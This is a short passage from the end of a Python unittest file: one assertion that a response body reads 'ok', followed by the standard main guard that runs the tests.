        self.assertEqual(body.strip(), "ok")


if __name__ == "__main__":
    unittest.main()
